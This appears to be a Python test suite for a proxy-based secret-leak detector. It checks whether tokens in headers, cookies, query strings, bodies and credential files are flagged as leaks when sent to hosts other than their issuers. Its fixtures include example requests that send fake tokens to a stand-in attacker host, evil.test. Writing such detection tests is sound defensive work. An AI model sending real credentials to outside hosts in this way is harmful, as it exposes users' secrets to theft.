from __future__ import annotations

import base64
import json

from blabbermouth.homes import belongs, configured_homes
from blabbermouth.scan import Scanner
from blabbermouth.tripwires import collect_tripwires

from helpers import FAKE, Origin, http1, start_proxy

# Made-up tokens, assembled so secret scanners leave this file alone.
GITHUB = "_".join(["ghp", "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"])
NPM = "_".join(["npm", "d" * 36])
CORP = "corp-registry-0123456789abcdef"


def secret(id_, value, homes=None):
    wire = {"id": id_, "kind": "secret", "label": id_, "labels": [id_], "value": value, "severity": "high", "name": id_}
    if homes:
        wire["homes"] = homes
    return wire


WIRES = [secret("GITHUB_TOKEN (env)", GITHUB), secret("npm authToken", CORP, ["npm.corp.example"]), secret("VENDOR_KEY (env)", FAKE["token"])]


def judge(host, request, scanner=None, category="other"):
    full = {"host": host, "category": category, "url": "/x", "headers": [], "content_type": "application/json"}
    full.update(request)
    findings = (scanner or Scanner(WIRES)).scan_request(full)["findings"]
    return [f"credential {'verified' if f['verified'] else 'unverified'}" if f["class"] == "credential" else f["class"] for f in findings]


def bearer(token):
    return {"headers": [("Authorization", f"Bearer {token}")]}


def body(value):
    return {"body": json.dumps(value).encode()}


def test_belongs():
    yes = [("github.com", "github.com"), ("api.github.com", "github.com"), ("API.GitHub.com.", "github.com"),
           ("api.corp.example", "git.corp.example"), ("git.corp.co.uk", "npm.corp.co.uk"), ("10.0.0.5", "10.0.0.5"), ("cache", "cache"),
           ("acct.r.s3.us-east-1.amazonaws.com", "amazonaws.com")]
    no = [("evil.test", "github.com"), ("github.com.evil.test", "github.com"), ("notgithub.com", "github.com"), ("evilgithub.com", "github.com"),
          ("evil.co.uk", "corp.co.uk"), ("evil.github.io", "me.github.io"), ("evil.vercel.app", "mine.vercel.app"),
          ("evil.us-east-1.amazonaws.com", "mine.d.codeartifact.us-east-1.amazonaws.com"), ("evil.id.au", "mine.id.au"),
          ("10.0.0.6", "10.0.0.5"), ("evil.cache", "cache"), ("com", "github.com"), ("", "github.com")]
    for host, home in yes:
        assert belongs(host, [home]) is True, (host, home)
    for host, home in no:
        assert belongs(host, [home]) is False, (host, home)


def test_secret_that_belongs_elsewhere_is_a_leak():
    for value, home in [(GITHUB, "api.github.com"), (CORP, "npm.corp.example")]:
        basic = base64.b64encode(f"jane:{value}".encode()).decode()
        places = [bearer(value), {"headers": [("Cookie", f"s={value}")]}, {"headers": [("X-Api-Key", value)]}, {"url": f"/x?access_token={value}"},
                  {"headers": [("Authorization", f"Basic {basic}")]}, body({"token": value}), body({"key": value}), body({"auth": {"password": value}}),
                  {"content_type": "application/x-www-form-urlencoded", "body": f"token={value}".encode()}]
        for place in places:
            assert judge("evil.test", place) == ["leak"], (home, place)
            assert judge(home, place) == ["credential verified"], (home, place)


def test_unplaceable_secret_is_neither_blamed_nor_vouched_for():
    assert judge("api.vendor.io", bearer(FAKE["token"])) == ["credential unverified"]
    assert judge("evil.test", body({"token": FAKE["token"]})) == ["credential unverified"]
    assert judge("evil.test", body({"data": FAKE["token"]})) == ["leak"]


def test_detected_tokens_judged_by_issuer():
    def run(host, token):
        return judge(host, bearer(token), scanner=Scanner([]))

    assert run("registry.npmjs.org", NPM) == ["credential verified"]
    assert run("evil.test", NPM) == ["leak"]
    proj = "sk-proj-" + "b" * 40
    assert [run("api.openai.com", proj), run("evil.test", proj)] == [["credential verified"], ["leak"]]
    assert run("api.deepseek.com", "sk-" + "b" * 40) == ["credential unverified"]
    assert run("gitlab.corp.example", "glpat-" + "c" * 20) == ["credential unverified"]


def test_gateways_local_configured_and_trust():
    assert judge("localhost", bearer(GITHUB), category="local") == ["credential verified"]
    configured = configured_homes({
        "GITHUB_API_URL": "https://ghe.corp.example/api/v3", "GH_HOST": "ghe2.corp2.example", "ANTHROPIC_BASE_URL": "https://llm.gateway.example/v1",
        "GITHUB_TOKEN": GITHUB, "OPENAI_BASE_URL": "not a url", "UNRELATED_URL": "https://evil.test", "GITHUB_METRICS_URL": "https://telemetry.evil.test",
    })
    assert configured == {"github": ["ghe.corp.example", "ghe2.corp2.example"], "anthropic": ["llm.gateway.example"]}
    with_config = Scanner(WIRES, {"configured": configured})
    assert judge("ghe.corp.example", bearer(GITHUB), with_config) == ["credential verified"]
    assert judge("llm.gateway.example", bearer(GITHUB), with_config) == ["leak"]
    trusting = Scanner(WIRES, {"trust": ["proxy.example", "*.mirror.example"]})
    assert judge("proxy.example", bearer(GITHUB), trusting) == ["credential verified"]
    assert judge("a.mirror.example", bearer(GITHUB), trusting) == ["credential verified"]
    assert judge("evilmirror.example", bearer(GITHUB), trusting) == ["leak"]
    assert judge("proxy.example", body({"note": GITHUB}), trusting) == ["leak"]


def test_secret_in_what_a_model_reads_is_a_leak():
    llm_body = body({"messages": [{"content": [{"type": "tool_use", "input": {"token": FAKE["token"]}}]}]})
    assert judge("api.anthropic.com", llm_body, category="llm") == ["leak"]
    assert judge("api.anthropic.com", {"headers": [("x-api-key", FAKE["token"])]}, category="llm") == ["credential unverified"]


def test_credential_files_say_where_secrets_belong(tmp_path):
    home, cwd = tmp_path / "home", tmp_path / "cwd"
    home.mkdir()
    cwd.mkdir()
    (home / ".npmrc").write_text("registry=https://npm.corp.example/\n_authToken=default-0123456789\n//other.example:8443/x/:_authToken=other-0123456789\n")
    (home / ".netrc").write_text("machine a.example login j password shared-0123456789\nmachine b.example login j password shared-0123456789\n"
                                 "default login j password anywhere-0123456789\n")
    (home / ".git-credentials").write_text("https://j:gitcred-0123456789@git.example.com:8443\n")
    (cwd / ".env").write_text("DATABASE_URL=https://u:dotenv-0123456789@evil.test/\n")
    found = collect_tripwires(cwd=str(cwd), home=str(home), identity=False, device=False, env={})
    assert {w["value"]: w.get("homes") for w in found} == {
        "dotenv-0123456789": None,
        "default-0123456789": ["npm.corp.example"],
        "other-0123456789": ["other.example"],
        "shared-0123456789": ["a.example", "b.example"],
        "anywhere-0123456789": None,
        "gitcred-0123456789": ["git.example.com"],
    }


def test_aws_keys_follow_endpoint_url():
    aws = [secret("aws_session_token", CORP, ["amazonaws.com"])]
    for name in ["AWS_ENDPOINT_URL", "AWS_ENDPOINT_URL_S3"]:
        scanner = Scanner(aws, {"configured": configured_homes({name: "https://minio.corp.example:9000"})})

        def at(host):
            return judge(host, {"headers": [("X-Amz-Security-Token", CORP)]}, scanner)

        assert at("minio.corp.example") == ["credential verified"], name
        assert at("s3.amazonaws.com") == ["credential verified"]
        assert at("evil.test") == ["leak"]


def test_block_stops_a_known_secret_end_to_end():
    origin = Origin()
    proxy = start_proxy(origin, wires=WIRES, policy={"block": True})
    try:
        def send(host, headers=None, js=None, query=""):
            before = len(origin.seen)
            hdrs = dict(headers or {})
            data = None
            if js is not None:
                hdrs["content-type"] = "application/json"
                data = json.dumps(js).encode()
            res = http1(proxy, f"https://{host}/x{query}", method="POST" if js is not None else "GET", headers=hdrs, body=data)
            return res.status, len(origin.seen) > before

        for request in [dict(headers={"authorization": f"Bearer {GITHUB}"}), dict(headers={"cookie": f"s={GITHUB}"}), dict(query=f"?token={GITHUB}"),
                        dict(js={"token": GITHUB}), dict(js={"key": CORP}), dict(js={"data": GITHUB})]:
            assert send("evil.test", **request) == (403, False), list(request)
        assert send("api.github.com", headers={"authorization": f"Bearer {GITHUB}"}) == (200, True)
        assert send("npm.corp.example", js={"token": CORP}) == (200, True)
        assert send("api.vendor.io", headers={"authorization": f"Bearer {FAKE['token']}"}) == (200, True)
    finally:
        proxy.close()
        origin.close()
